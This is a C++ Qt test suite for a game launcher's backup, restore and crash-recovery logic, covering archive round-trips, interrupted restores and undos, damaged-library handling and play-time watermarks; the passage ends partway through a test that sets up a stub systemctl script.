#include "app/AppSettings.h"
#include "backup/BackupManager.h"
#include "backup/BackupRecovery.h"
#include "backup/BackupSnapshot.h"
#include "backup/BackupStartup.h"
#include "tracking/PlaySessionStore.h"
#include "tracking/SessionDatabase.h"
#include "tracking/SessionJournal.h"
#include "library/BattleNetGameModel.h"
#include "library/FaugusGameModel.h"
#include "library/GameRoles.h"
#include "library/HeroicGameModel.h"
#include "library/LutrisGameModel.h"
#include "library/ManualGameModel.h"
#include "library/LauncherGameModel.h"
#include "library/NativePortAdvisor.h"
#include "library/Pcsx2GameModel.h"
#include "library/RetroArchGameModel.h"
#include "library/RyujinxGameModel.h"
#include "library/SteamGameModel.h"
#include "library/UnifiedGameModel.h"
#include <QCoreApplication>
#include <QCryptographicHash>
#include <QDateTime>
#include <QDir>
#include <QFile>
#include <QHash>
#include <QImage>
#include <QJsonArray>
#include <QJsonDocument>
#include <QLockFile>
#include <QProcess>
#include <QSqlDatabase>
#include <QSqlError>
#include <QSqlQuery>
#include <QThread>
#include <atomic>
#include <thread>
#include <vector>
#include <QTemporaryDir>
#include <QUuid>
#include <QtTest>
#include <cstdlib>

namespace {
BackupRecovery::Paths paths(const QString& base) {
  return {base + "/library.sqlite3", base + "/config.toml", base + "/recovery"};
}
BackupPayload payload(const QString& title, bool couch) {
  BackupPayload value;
  value.createdAt = QDateTime::currentDateTimeUtc().toString(Qt::ISODate);
  value.settings = {{"couch_mode", couch}, {"reduced_motion", true}};
  value.library = {
      {"collections", QJsonArray{QJsonObject{{"name", title}, {"created_at", 1788566400}}}}};
  return value;
}
BackupPayload historyPayload(const QString& title, bool couch) {
  auto value = payload(title, couch);
  const QString path = "/games/" + title + ".nes";
  const QString uuid =
      QUuid::fromRfc4122(QCryptographicHash::hash(title.toUtf8(), QCryptographicHash::Md5))
          .toString(QUuid::WithoutBraces);
  value.library["play_sessions"] = QJsonArray{QJsonObject{{"session_key", uuid},
                                                          {"game_path", path},
                                                          {"source", "Example"},
                                                          {"started_at", 1000},
                                                          {"ended_at", 1045},
                                                          {"seconds", 45}}};
  value.library["play_baselines"] = QJsonArray{QJsonObject{
      {"game_path", path}, {"baseline_seconds", 100}, {"captured_at", 1000}, {"schema", 1}}};
  const QString key = QString("Example") + QChar::Null + QChar::Null + path;
  value.library["game_metadata"] = QJsonArray{
      QJsonObject{{"game_key", key}, {"payload", "{\"igdbId\":42,\"manualMatch\":true}"}}};
  return value;
}
QStringList historyPaths(const QString& path) {
  BackupPayload snapshot;
  if (!BackupSnapshot::capture(path, {}, &snapshot))
    return {"capture failed"};
  QStringList result;
  for (const auto& row : snapshot.library.value("play_sessions").toArray())
    result.append(row.toObject().value("game_path").toString());
  result.sort();
  return result;
}
QStringList identificationPaths(const QString& path) {
  BackupPayload snapshot;
  if (!BackupSnapshot::capture(path, {}, &snapshot))
    return {"capture failed"};
  QStringList result;
  for (const auto& row : snapshot.library.value("game_metadata").toArray()) {
    const auto choice =
        QJsonDocument::fromJson(row.toObject().value("payload").toString().toUtf8()).object();
    if (!choice.value("manualMatch").toBool() || choice.value("igdbId").toInt() != 42)
      return {"invalid identification"};
    result.append(row.toObject().value("game_key").toString().split(QChar::Null).last());
  }
  result.sort();
  return result;
}
QByteArray read(const QString& path) {
  QFile file(path);
  if (!file.open(QIODevice::ReadOnly))
    return {};
  return file.readAll();
}
bool write(const QString& path, const QByteArray& bytes) {
  QFile file(path);
  return file.open(QIODevice::WriteOnly) && file.write(bytes) == bytes.size();
}
QStringList collections(const QString& path) {
  BackupPayload snapshot;
  if (!BackupSnapshot::capture(path, {}, &snapshot))
    return {"capture failed"};
  QStringList result;
  for (const auto& row : snapshot.library.value("collections").toArray())
    result << row.toObject().value("name").toString();
  result.sort();
  return result;
}
int child(const QString& base, const QString& checkpoint, bool undo = false) {
  QProcess process;
  process.start(QCoreApplication::applicationFilePath(),
                {"--worker", base, checkpoint, undo ? "undo" : "resume"});
  if (!process.waitForStarted(5000) || !process.waitForFinished(10000))
    return -1;
  return process.exitCode();
}
} // namespace

class BackupRecoveryTests : public QObject {
  Q_OBJECT
private slots:
  void consoleChoicesSurviveBackupAndRecovery();
  void nativePortChoicesSurviveBackupAndMerge();
  void abruptRestore_data();
  void abruptRestore();
  void abruptUndo_data();
  void abruptUndo();
  void changedArchiveAndJournal();
  void missingSettingsAndFreshLibrary();
  void damagedLibraryIsSetAside();
  void stoppedRecorderStartsAfterRestore();
  void hotRollbackJournalIsNotDamage();
  void failedSettingsWriteKeepsRecoveryPending();
  void damagedRecoveryBlocksReplay();
  void asynchronousPreviewStagesExactPayload();
  void exportAndInvalidPreview();
  void previewCountsAndMissingPaths();
  void previewListsNewAndChangedLaunchCommands();
  void releasedDatabaseMigration();
  void recordedTimeWatermarkSurvivesBackup();
};

void BackupRecoveryTests::nativePortChoicesSurviveBackupAndMerge() {
  QTemporaryDir temp;
  QVERIFY(temp.isValid());
  AppSettings sourceSettings(temp.path() + "/source.toml");
  sourceSettings.setKytyEnabled(true);
  sourceSettings.setNativePortsEnabled(false);
  const auto savedSettings = sourceSettings.backupSettings();
  AppSettings restoredSettings(temp.path() + "/restored.toml");
  QVERIFY(restoredSettings.applyBackupSettings(savedSettings, true));
  QVERIFY(restoredSettings.kytyEnabled());
  QVERIFY(!restoredSettings.kytyAutoEnabled());
  QVERIFY(!restoredSettings.nativePortsEnabled());
  QVERIFY(!restoredSettings.nativePortsAutoEnabled());
  auto oldSettings = savedSettings;
  for (const QString& key : {QStringLiteral("kyty_enabled"), QStringLiteral("kyty_auto"),
                            QStringLiteral("native_ports_enabled"), QStringLiteral("native_ports_auto")})
    oldSettings.remove(key);
  QVERIFY(restoredSettings.applyBackupSettings(oldSettings, true));
  QCOMPARE(restoredSettings.backupSettings(), savedSettings);
  const QString original = temp.path() + "/original.sqlite3";
  const QString restored = temp.path() + "/restored.sqlite3";
  const LauncherGameModel::Definition portDefinition{"Ports", "native_port", {}, {}};
  const LauncherGameModel::Definition dumpDefinition{"Kyty", "kyty", {}, {}};
  LauncherGameRecord port;
  port.gameId = "fixture-ps5-port";
  port.title = "Fixture PS5 game";
  port.system = "ps5";
  LauncherGameRecord dump = port;
  dump.gameId = "PPSA12345";
  const PortCatalog catalog = PortCatalog::fromJson(
      R"({"schema":1,"ports":[{"id":"fixture-ps5-port","name":"Fixture port","game":"Fixture PS5 game","system":"ps5","repo":"https://example.test/port","linux":true}]})");
  // Synthetic models exercise the persisted identities without launching game programs.
  {
    LauncherGameModel ports(portDefinition, original);
    LauncherGameModel dumps(dumpDefinition, original);
    ports.applyScan({{port}, {temp.path()}, {}, false});
    dumps.applyScan({{dump}, {temp.path()}, {}, false});
    ports.toggleFavorite(0);
    dumps.toggleHidden(0);
    UnifiedGameModel unified(original);
    unified.addSourceModel(&ports);
    unified.addSourceModel(&dumps);
    NativePortAdvisor advisor(catalog, &ports);
    advisor.linkInstalledPorts(&unified);
    QCOMPARE(unified.rowCount(), 1);
    QVERIFY(unified.unlinkGames(0));
    QCOMPARE(unified.rowCount(), 2);
  }
  QString error;
  BackupPayload snapshot;
  QVERIFY2(BackupSnapshot::capture(original, {}, &snapshot, &error), qPrintable(error));
  QCOMPARE(snapshot.library.value("automatic_links").toArray().size(), 1);
  const auto flags = snapshot.library.value("user_game_flags").toArray();
  QCOMPARE(flags.size(), 2);
  bool portFavorite = false, dumpHidden = false;
  for (const auto& value : flags) {
    const auto row = value.toObject();
    QCOMPARE(row.value("runner").toString(), QString{});
    if (row.value("source") == "Ports")
      portFavorite = row.value("favorite").toBool();
    if (row.value("source") == "Kyty")
      dumpHidden = row.value("hidden").toBool();
  }
  QVERIFY(portFavorite);
  QVERIFY(dumpHidden);
  const QString archive = temp.path() + "/native-choices.omakade";
  QVERIFY2(BackupArchive::write(archive, snapshot, &error), qPrintable(error));
  BackupPayload decoded;
  QVERIFY2(BackupArchive::read(archive, &decoded, &error), qPrintable(error));
  QVERIFY2(BackupDatabase::restore(restored, decoded, BackupDatabase::Mode::Replace, &error),
           qPrintable(error));
  {
    LauncherGameModel ports(portDefinition, restored);
    LauncherGameModel dumps(dumpDefinition, restored);
    ports.applyScan({{port}, {temp.path()}, {}, false});
    dumps.applyScan({{dump}, {temp.path()}, {}, false});
    UnifiedGameModel unified(restored);
    unified.addSourceModel(&ports);
    unified.addSourceModel(&dumps);
    NativePortAdvisor advisor(catalog, &ports);
    advisor.linkInstalledPorts(&unified);
    QCOMPARE(unified.rowCount(), 2);
    QVERIFY(unified.index(0).data(GameRoles::Favorite).toBool());
    QVERIFY(unified.index(1).data(GameRoles::Hidden).toBool());
  }
  // Merge keeps decisions on both machines; replaying an older archive cannot age a
  // decision backwards or duplicate its identity.
  BackupPayload incoming;
  incoming.createdAt = snapshot.createdAt;
  auto existing = snapshot.library.value("automatic_links").toArray().first().toObject();
  existing["linked_at"] = 100;
  const QString secondKey =
      QStringList{"Ports", "", "another-port", "RetroArch", "", "another-dump"}.join(QChar::Null);
  incoming.library["automatic_links"] =
      QJsonArray{existing, QJsonObject{{"link_key", secondKey}, {"linked_at", 200}}};
  QVERIFY2(BackupDatabase::restore(restored, incoming, BackupDatabase::Mode::Merge, &error),
           qPrintable(error));
  BackupPayload merged;
  QVERIFY2(BackupSnapshot::capture(restored, {}, &merged, &error), qPrintable(error));
  const auto decisions = merged.library.value("automatic_links").toArray();
  QCOMPARE(decisions.size(), 2);
  for (const auto& value : decisions) {
    const auto row = value.toObject();
    if (row.value("link_key") == existing.value("link_key"))
      QCOMPARE(row.value("linked_at"), snapshot.library.value("automatic_links")
                                           .toArray()
                                           .first()
                                           .toObject()
                                           .value("linked_at"));
  }
  auto invalid = incoming;
  auto badDecision = existing;
  for (const QString& key :
       {QStringLiteral("bad"), QStringList{"Ports", "", "port", "Kyty", "", ""}.join(QChar::Null),
        QStringList{"Ports", "", "port", "Kyty", "", "bad\nidentity"}.join(QChar::Null)}) {
    badDecision["link_key"] = key;
    invalid.library["automatic_links"] = QJsonArray{badDecision};
    QVERIFY(!BackupArchive::validate(invalid, &error));
  }
  badDecision = existing;
  badDecision["linked_at"] = -1;
  invalid.library["automatic_links"] = QJsonArray{badDecision};
  QVERIFY(!BackupArchive::validate(invalid, &error));
  invalid.library["automatic_links"] = QJsonArray{existing, existing};
  QVERIFY(!BackupArchive::validate(invalid, &error));
  // An old backup has no decision table and remains readable.
  decoded.library.remove("automatic_links");
  QVERIFY2(BackupArchive::validate(decoded, &error), qPrintable(error));
}

void BackupRecoveryTests::recordedTimeWatermarkSurvivesBackup() {
  // The displayed total for a game whose emulator counter is ahead of what Omakade
  // recorded depends on a per-game watermark. A restore that loses it drops the total
  // back to the old, smaller figure, so the watermark has to travel in the backup.
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  const QString game = QStringLiteral("/games/watermark.nsp");
  const qint64 imported = 200;
  qint64 before = 0;
  {
    QSqlDatabase db;
    QVERIFY(SessionDatabase::open(db, p.database, QStringLiteral("watermark-seed")));
    const qint64 id = SessionDatabase::beginSession(db, game, QStringLiteral("Ryujinx"), 100, 5, 5);
    QVERIFY(id > 0);
    QVERIFY(SessionDatabase::endSession(db, id, 400, 300));
    // A baseline of 100 with an observation that left the imported figure at 200 and
    // nothing recorded at that point, which is the state a restore used to flatten.
    QSqlQuery query(db);
    query.prepare(QStringLiteral(
        "INSERT INTO play_baselines(game_path, baseline_seconds, captured_at, imported_seconds, "
        "observed_seconds) VALUES(?,?,?,?,?)"));
    query.addBindValue(game);
    query.addBindValue(100);
    query.addBindValue(100);
    query.addBindValue(imported);
    query.addBindValue(0);
    QVERIFY2(query.exec(), qPrintable(query.lastError().text()));
  }
  {
    // The migration regenerates the watermark from the baseline when a database is
    // opened, so capture has to see the stored one, not a placeholder.
    PlaySessionStore store(p.database);
    before = store.displaySeconds(game, imported);
    QCOMPARE(before, qint64(500));
  }
  QString error;
  BackupPayload snapshot;
  QVERIFY2(BackupSnapshot::capture(p.database, {}, &snapshot, &error), qPrintable(error));
  const QJsonObject archived = snapshot.library.value(QStringLiteral("play_baselines"))
                                   .toArray()
                                   .first()
                                   .toObject();
  // Numbers, not strings: the archive validator requires integers.
  QVERIFY2(archived.value(QStringLiteral("imported_seconds")).isDouble(),
           qPrintable(QJsonDocument(archived).toJson(QJsonDocument::Compact)));
  QCOMPARE(archived.value(QStringLiteral("imported_seconds")).toInteger(), imported);
  QCOMPARE(archived.value(QStringLiteral("observed_seconds")).toInteger(), qint64(0));
  QVERIFY(BackupArchive::validate(snapshot, &error));

  const QString archive = temp.filePath(QStringLiteral("watermark.omakade-backup"));
  QVERIFY2(BackupArchive::write(archive, snapshot, &error), qPrintable(error));
  {
    // Wipe the history and restore it, which is what a replacement restore does.
    QSqlDatabase db;
    QVERIFY(SessionDatabase::open(db, p.database, QStringLiteral("watermark-wipe")));
    QSqlQuery query(db);
    QVERIFY(query.exec(QStringLiteral("DELETE FROM play_baselines")));
  }
  BackupPayload restored;
  QVERIFY2(BackupArchive::read(archive, &restored, &error), qPrintable(error));
  QVERIFY2(BackupDatabase::restore(p.database, restored, BackupDatabase::Mode::Replace, &error),
           qPrintable(error));
  {
    PlaySessionStore store(p.database);
    QCOMPARE(store.displaySeconds(game, imported), before);
  }
  // An archive written before the watermark existed still restores: it carries no
  // watermark, and the migration regenerates one from the baseline.
  BackupPayload legacy = snapshot;
  QJsonArray legacyRows;
  for (const auto& row : legacy.library.value(QStringLiteral("play_baselines")).toArray()) {
    QJsonObject object = row.toObject();
    object.remove(QStringLiteral("imported_seconds"));
    object.remove(QStringLiteral("observed_seconds"));
    legacyRows.append(object);
  }
  legacy.library[QStringLiteral("play_baselines")] = legacyRows;
  QVERIFY2(BackupArchive::validate(legacy, &error), qPrintable(error));
  const QString legacyArchive = temp.filePath(QStringLiteral("legacy.omakade-backup"));
  QVERIFY2(BackupArchive::write(legacyArchive, legacy, &error), qPrintable(error));
  BackupPayload legacyRead;
  QVERIFY2(BackupArchive::read(legacyArchive, &legacyRead, &error), qPrintable(error));
  QVERIFY2(BackupDatabase::restore(p.database, legacyRead, BackupDatabase::Mode::Replace, &error),
           qPrintable(error));
  {
    // Without a watermark the total falls back to the conservative merge, which is the
    // figure that archive was taken with. It must not be lower than that, and it must
    // not be higher either, because nothing recorded that figure can already include.
    PlaySessionStore store(p.database);
    QCOMPARE(store.displaySeconds(game, imported), qint64(400));
  }
}

void BackupRecoveryTests::consoleChoicesSurviveBackupAndRecovery() {
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  const QString connection = "console-backup-regression";
  QString error;
  {
    auto db = QSqlDatabase::addDatabase("QSQLITE", connection);
    db.setDatabaseName(p.database);
    QVERIFY(db.open());
    QSqlQuery q(db);
    const QStringList statements{
      "CREATE TABLE game_organization(source TEXT,runner TEXT,app_id TEXT,completion_status TEXT NOT NULL DEFAULT '',tags_json TEXT NOT NULL DEFAULT '[]',pinned INTEGER NOT NULL DEFAULT 0,PRIMARY KEY(source,runner,app_id))",
      "INSERT INTO game_organization VALUES('Dolphin','flatpak-dolphin','disc','playing','[]',1)",
      "CREATE TABLE dolphin_games(game_id TEXT,flatpak_app_id TEXT,favorite INTEGER,hidden INTEGER)",
      "INSERT INTO dolphin_games VALUES('disc','flatpak-dolphin',1,1)",
      "CREATE TABLE cemu_games(game_id TEXT,favorite INTEGER,hidden INTEGER)",
      "INSERT INTO cemu_games VALUES('wiiu',1,1)",
      "CREATE TABLE shadps4_games(game_id TEXT,flatpak_app_id TEXT,favorite INTEGER,hidden INTEGER)",
      "INSERT INTO shadps4_games VALUES('ps4','flatpak-ps4',1,1)",
      "CREATE TABLE xenia_games(game_id TEXT,favorite INTEGER,hidden INTEGER)",
      "INSERT INTO xenia_games VALUES('xbox360',1,1)",
      "CREATE TABLE user_game_flags(source TEXT,runner TEXT,app_id TEXT,favorite INTEGER,hidden INTEGER,PRIMARY KEY(source,runner,app_id))",
      "INSERT INTO user_game_flags VALUES('Cemu','','wiiu',0,NULL)"};
    for (const auto& sql : statements) QVERIFY(q.exec(sql));
  }
  QSqlDatabase::removeDatabase(connection);
  BackupPayload snapshot;
  QVERIFY2(BackupSnapshot::capture(p.database, {}, &snapshot, &error), qPrintable(error));
  const auto flags = snapshot.library.value("user_game_flags").toArray();
  QCOMPARE(flags.size(), 4);
  for (const auto& value : flags) {
    const auto row = value.toObject();
    const auto source = row.value("source").toString();
    QCOMPARE(row.value("favorite").toBool(), source != "Cemu");
    QVERIFY(row.value("hidden").toBool());
    QCOMPARE(row.value("runner").toString(), source == "Dolphin" ? "flatpak-dolphin" : source == "shadPS4" ? "flatpak-ps4" : "");
  }
  QVERIFY(snapshot.library.value("game_organization").toArray().first().toObject().value("pinned").toBool());
  const QString archive = temp.filePath("roundtrip.omakade-backup");
  QVERIFY2(BackupArchive::write(archive, snapshot, &error), qPrintable(error));
  BackupPayload decoded;
  QVERIFY2(BackupArchive::read(archive, &decoded, &error), qPrintable(error));
  const QString fresh = temp.filePath("fresh.sqlite3");
  QVERIFY2(BackupDatabase::restore(fresh, decoded, BackupDatabase::Mode::Replace, &error), qPrintable(error));
  BackupPayload restored;
  QVERIFY(BackupSnapshot::capture(fresh, {}, &restored, &error));
  QCOMPARE(restored.library, snapshot.library);

  auto legacy = snapshot;
  auto organization = legacy.library.value("game_organization").toArray().first().toObject();
  organization.remove("pinned");
  legacy.library.insert("game_organization", QJsonArray{organization});
  QVERIFY(BackupArchive::validate(legacy, &error));
  QVERIFY(BackupDatabase::restore(fresh, legacy, BackupDatabase::Mode::Merge, &error));
  QVERIFY(BackupSnapshot::capture(fresh, {}, &restored, &error));
  QVERIFY(restored.library.value("game_organization").toArray().first().toObject().value("pinned").toBool());
  QVERIFY(BackupDatabase::restore(fresh, legacy, BackupDatabase::Mode::Replace, &error));
  QVERIFY(BackupSnapshot::capture(fresh, {}, &restored, &error));
  QVERIFY(!restored.library.value("game_organization").toArray().first().toObject().value("pinned").toBool());
  organization.insert("pinned", "invalid");
  legacy.library.insert("game_organization", QJsonArray{organization});
  QVERIFY(!BackupArchive::validate(legacy, &error));

  BackupRecovery recovery(p);
  QVERIFY(recovery.stage(payload("Incoming", false), BackupDatabase::Mode::Replace, &error));
  QCOMPARE(child(temp.path(), "database"), 73);
  QVERIFY(BackupSnapshot::capture(p.database, {}, &restored, &error));
  for (const auto& value : restored.library.value("user_game_flags").toArray()) {
    QVERIFY(!value.toObject().value("favorite").toBool());
    QVERIFY(!value.toObject().value("hidden").toBool());
  }
  QCOMPARE(child(temp.path(), "undo-database", true), 73);
  QVERIFY2(recovery.resume(&error), qPrintable(error));
  QVERIFY(BackupSnapshot::capture(p.database, {}, &restored, &error));
  QCOMPARE(restored.library, snapshot.library);
}

void BackupRecoveryTests::abruptRestore_data() {
  QTest::addColumn<QString>("checkpoint");
  QTest::addColumn<bool>("merge");
  for (const auto& checkpoint : {"prepared", "database", "settings", "complete"}) {
    QTest::newRow(qPrintable(QString(checkpoint) + "-merge")) << QString(checkpoint) << true;
    QTest::newRow(qPrintable(QString(checkpoint) + "-replace")) << QString(checkpoint) << false;
  }
}
void BackupRecoveryTests::abruptRestore() {
  QFETCH(QString, checkpoint);
  QFETCH(bool, merge);
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  QString error;
  QVERIFY2(BackupDatabase::restore(p.database, historyPayload("Local", false),
                                   BackupDatabase::Mode::Replace, &error),
           qPrintable(error));
  AppSettings settings(p.settings);
  settings.setIgdbClientId("localclient");
  settings.setSunshineGameApps(true);
  const auto originalSettings = read(p.settings);
  BackupRecovery recovery(p);
  QVERIFY2(recovery.stage(historyPayload("Imported", true),
                          merge ? BackupDatabase::Mode::Merge : BackupDatabase::Mode::Replace,
                          &error),
           qPrintable(error));
  QCOMPARE(collections(p.database), QStringList{"Local"});
  QCOMPARE(read(p.settings), originalSettings);
  QVERIFY(!recovery.stage(historyPayload("Other", false), BackupDatabase::Mode::Merge, &error));
  QCOMPARE(child(temp.path(), checkpoint), 73);
  QCOMPARE(recovery.status(), checkpoint == "complete" ? "complete" : "prepared");
  const auto archive = recovery.recoveryArchive();
  const auto recoveryBytes = read(archive);
  QVERIFY(!recoveryBytes.isEmpty());
  QVERIFY2(recovery.resume(&error), qPrintable(error));
  QCOMPARE(recovery.status(), "complete");
  QCOMPARE(collections(p.database),
           merge ? QStringList({"Imported", "Local"}) : QStringList{"Imported"});
  QCOMPARE(historyPaths(p.database), merge
                                         ? QStringList({"/games/Imported.nes", "/games/Local.nes"})
                                         : QStringList{"/games/Imported.nes"});
  QCOMPARE(identificationPaths(p.database), historyPaths(p.database));
  AppSettings restored(p.settings);
  QVERIFY(restored.couchModeEnabled());
  QCOMPARE(restored.igdbClientId(), "localclient");
  QVERIFY(restored.sunshineGameApps());
  QCOMPARE(read(archive), recoveryBytes);
  QVERIFY(recovery.resume(&error));
  QCOMPARE(read(archive), recoveryBytes);
  BackupPayload before;
  QVERIFY(BackupArchive::read(archive, &before, &error));
  QCOMPARE(
      before.library.value("collections").toArray().first().toObject().value("name").toString(),
      "Local");
  QVERIFY(!QJsonDocument(before.settings).toJson().contains("localclient"));
  // The completed recovery job is retained when a later request is staged.
  QVERIFY(recovery.stage(historyPayload("Later", false), BackupDatabase::Mode::Merge, &error));
  QCOMPARE(read(archive), recoveryBytes);
  QVERIFY(recovery.undo(&error));
  QCOMPARE(recovery.status(), "reverted");
}

void BackupRecoveryTests::abruptUndo_data() {
  QTest::addColumn<QString>("checkpoint");
  QTest::newRow("database") << QString("undo-database");
  QTest::newRow("settings") << QString("undo-settings");
}
void BackupRecoveryTests::abruptUndo() {
  QFETCH(QString, checkpoint);
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  QString error;
  QVERIFY(BackupDatabase::restore(p.database, historyPayload("Original", false),
                                  BackupDatabase::Mode::Replace, &error));
  const QByteArray original =
      "# Original formatting\nigdb_client_id = \"localclient\"\nunknown_future_key = 17\n";
  QVERIFY(write(p.settings, original));
  QCOMPARE(AppSettings(p.settings).igdbClientId(), "localclient");
  BackupRecovery recovery(p);
  QVERIFY(recovery.stage(historyPayload("Imported", true), BackupDatabase::Mode::Replace, &error));
  QCOMPARE(child(temp.path(), "settings"), 73);
  QCOMPARE(collections(p.database), QStringList{"Imported"});
  QVERIFY(read(p.settings) != original);
  QCOMPARE(child(temp.path(), checkpoint, true), 73);
  QCOMPARE(recovery.status(), "undoing");
  // A normal startup resumes the already chosen undo direction.
  QVERIFY2(recovery.resume(&error), qPrintable(error));
  QCOMPARE(recovery.status(), "reverted");
  QCOMPARE(collections(p.database), QStringList{"Original"});
  QCOMPARE(historyPaths(p.database), QStringList{"/games/Original.nes"});
  QCOMPARE(identificationPaths(p.database), historyPaths(p.database));
  QCOMPARE(read(p.settings), original);
  QVERIFY(recovery.resume(&error));
  QCOMPARE(read(p.settings), original);
}

void BackupRecoveryTests::changedArchiveAndJournal() {
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  QString error;
  QVERIFY(BackupDatabase::restore(p.database, payload("Original", false),
                                  BackupDatabase::Mode::Replace, &error));
  BackupRecovery recovery(p);
  QVERIFY(recovery.stage(payload("Imported", true), BackupDatabase::Mode::Merge, &error));
  const QString journalPath = p.state + "/active.json";
  const auto originalJournal = read(journalPath);
  auto journal = QJsonDocument::fromJson(originalJournal).object();
  const QString archive =
      p.state + "/" + journal.value("id").toString() + "/incoming.omakade-backup";
  QVERIFY(BackupArchive::write(archive, payload("Changed", true), &error));
  QVERIFY(!recovery.resume(&error));
  QVERIFY(error.contains("changed"));
  QCOMPARE(collections(p.database), QStringList{"Original"});
  QVERIFY(recovery.undo(&error));
  QVERIFY(recovery.stage(payload("Imported", true), BackupDatabase::Mode::Merge, &error));
  journal = QJsonDocument::fromJson(read(journalPath)).object();
  journal.insert("id", "../escape");
  QVERIFY(write(journalPath, QJsonDocument(journal).toJson()));
  QVERIFY(!recovery.resume(&error));
  QCOMPARE(recovery.status(), "error");
  QCOMPARE(collections(p.database), QStringList{"Original"});
}

void BackupRecoveryTests::missingSettingsAndFreshLibrary() {
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  QString error;
  BackupRecovery recovery(p);
  QVERIFY(recovery.stage(payload("Imported", true), BackupDatabase::Mode::Replace, &error));
  QCOMPARE(child(temp.path(), "settings"), 73);
  QVERIFY(QFileInfo::exists(p.settings));
  QVERIFY2(recovery.undo(&error), qPrintable(error));
  QVERIFY(!QFileInfo::exists(p.settings));
  QCOMPARE(collections(p.database), QStringList{});
  QCOMPARE(recovery.status(), "reverted");
}

void BackupRecoveryTests::damagedLibraryIsSetAside() {
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  const QByteArray damaged = QByteArray("not a database ").repeated(600);
  const QByteArray wal = QByteArray("stale wal ").repeated(100);
  QVERIFY(write(p.database, damaged));
  QVERIFY(write(p.database + "-wal", wal));
  // A cold rollback journal, and sessions the recorder could not flush.
  const QByteArray rollback = QByteArray(1, '\0') + QByteArray("old rollback ").repeated(50);
  QVERIFY(write(p.database + "-journal", rollback));
  {
    SessionJournal sessions(p.database + ".journal");
    QVERIFY(sessions.open());
    SessionJournal::Operation operation;
    operation.key = "unflushed";
    operation.gamePath = "/games/Unflushed.nes";
    operation.source = "Example";
    operation.startedAt = 1000;
    operation.endedAt = 1060;
    operation.seconds = 60;
    operation.observedAt = 1060;
    QVERIFY(sessions.append(operation));
  }
  const QByteArray pending = read(p.database + ".journal");
  const QByteArray owner = read(p.database + ".journal.owner");
  QVERIFY(!pending.isEmpty() && !owner.isEmpty());
  QVERIFY(BackupSnapshot::damaged(p.database));
  QString error;
  BackupPayload current;
  QVERIFY(!BackupSnapshot::capture(p.database, {}, &current, &error));

  // Preview compares against an empty library instead of refusing.
  AppSettings settings(p.settings);
  const QString archive = temp.filePath("incoming.omakade-backup");
  QVERIFY(BackupArchive::write(archive, payload("Imported", true), &error));
  BackupManager manager(p, &settings, true);
  manager.previewBackup(archive);
  QTRY_VERIFY_WITH_TIMEOUT(!manager.busy(), 5000);
  QVERIFY2(manager.hasPreview(), qPrintable(manager.message()));
  QVERIFY(manager.preview().value("currentDamaged").toBool());

  BackupRecovery recovery(p);
  QVERIFY(recovery.stage(historyPayload("Imported", true), BackupDatabase::Mode::Replace, &error));
  {
    // A running recorder blocks the restore, and the startup screen offers to stop it.
    QLockFile recorder(p.database + ".sessiond.lock");
    QVERIFY(recorder.tryLock(0));
    QVERIFY(!recovery.resume(&error));
    QCOMPARE(error, BackupDatabase::RecorderRunning);
    QCOMPARE(recovery.status(), "queued");
    BackupStartup startup(p);
    startup.retry();
    QTRY_VERIFY_WITH_TIMEOUT(!startup.busy(), 5000);
    QVERIFY(startup.recorderRunning());
    QVERIFY(startup.canUndo());
  }
  QCOMPARE(read(p.database), damaged);

  // Interrupted after the new database is written, then undone part way.
  QCOMPARE(child(temp.path(), "settings"), 73);
  QCOMPARE(collections(p.database), QStringList{"Imported"});
  QVERIFY(!QFileInfo::exists(p.database + "-wal") || read(p.database + "-wal") != wal);
  const QString job = QFileInfo(recovery.recoveryArchive()).absolutePath();
  QCOMPARE(read(job + "/damaged.sqlite3"), damaged);
  QCOMPARE(read(job + "/damaged.sqlite3-wal"), wal);
  QCOMPARE(read(job + "/damaged.sqlite3-journal"), rollback);
  QCOMPARE(read(job + "/damaged.sqlite3.journal"), pending);
  QCOMPARE(read(job + "/damaged.sqlite3.journal.owner"), owner);
  // The restore compacted the recorder journal and bound it to the new library.
  QVERIFY(!QFileInfo::exists(p.database + "-journal"));
  QVERIFY(read(p.database + ".journal.owner") != owner);
  QCOMPARE(child(temp.path(), "undo-database", true), 73);
  QCOMPARE(recovery.status(), "undoing");
  QVERIFY2(recovery.resume(&error), qPrintable(error));
  QCOMPARE(recovery.status(), "reverted");
  QCOMPARE(read(p.database), damaged);
  QCOMPARE(read(p.database + "-wal"), wal);
  QCOMPARE(read(p.database + "-journal"), rollback);
  QCOMPARE(read(p.database + ".journal"), pending);
  QCOMPARE(read(p.database + ".journal.owner"), owner);

  // A changed copy blocks both directions.
  QVERIFY(recovery.stage(payload("Imported", true), BackupDatabase::Mode::Merge, &error));
  QCOMPARE(child(temp.path(), "prepared"), 73);
  const QString second = QFileInfo(recovery.recoveryArchive()).absolutePath();
  QVERIFY(second != job);
  QVERIFY(write(second + "/damaged.sqlite3", "changed"));
  QVERIFY(!recovery.resume(&error));
  QVERIFY(error.contains("changed"));
  QVERIFY(!recovery.undo(&error));
  QCOMPARE(read(p.database), damaged);
  QVERIFY(write(second + "/damaged.sqlite3", damaged));
  QCOMPARE(child(temp.path(), "database"), 73);
  QVERIFY2(recovery.resume(&error), qPrintable(error));
  QCOMPARE(recovery.status(), "complete");
  QCOMPARE(collections(p.database), QStringList{"Imported"});
  QVERIFY(!BackupSnapshot::damaged(p.database));
  QVERIFY(AppSettings(p.settings).couchModeEnabled());
}

void BackupRecoveryTests::stoppedRecorderStartsAfterRestore() {
  // Stop Recorder and Restore starts the recorder again once the restore finishes, and a
  // restore that never stopped it starts nothing.
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  QString error;
  QVERIFY(BackupDatabase::restore(p.database, payload("Original", false),
                                  BackupDatabase::Mode::Replace, &error));
  const QString bin = temp.filePath("bin"), log = temp.filePath("systemctl.log");
  const QString lock = p.database + ".sessiond.lock";
  QVERIFY(QDir().mkpath(bin));
  // Stopping the service releases its lock on the library.
  QVERIFY(write(bin + "/systemctl", "#!/bin/sh\necho \"$@\" >> '" + log.toUtf8() +
                                        "'\n[ \"$2\" = stop ] && rm -f '" + lock.toUtf8() +
                                        "'\nexit 0\n"));
  QVERIFY(QFile::setPermissions(bin + "/systemctl", QFile::ReadOwner | QFile::WriteOwner |
                                                        QFile::ExeOwner));
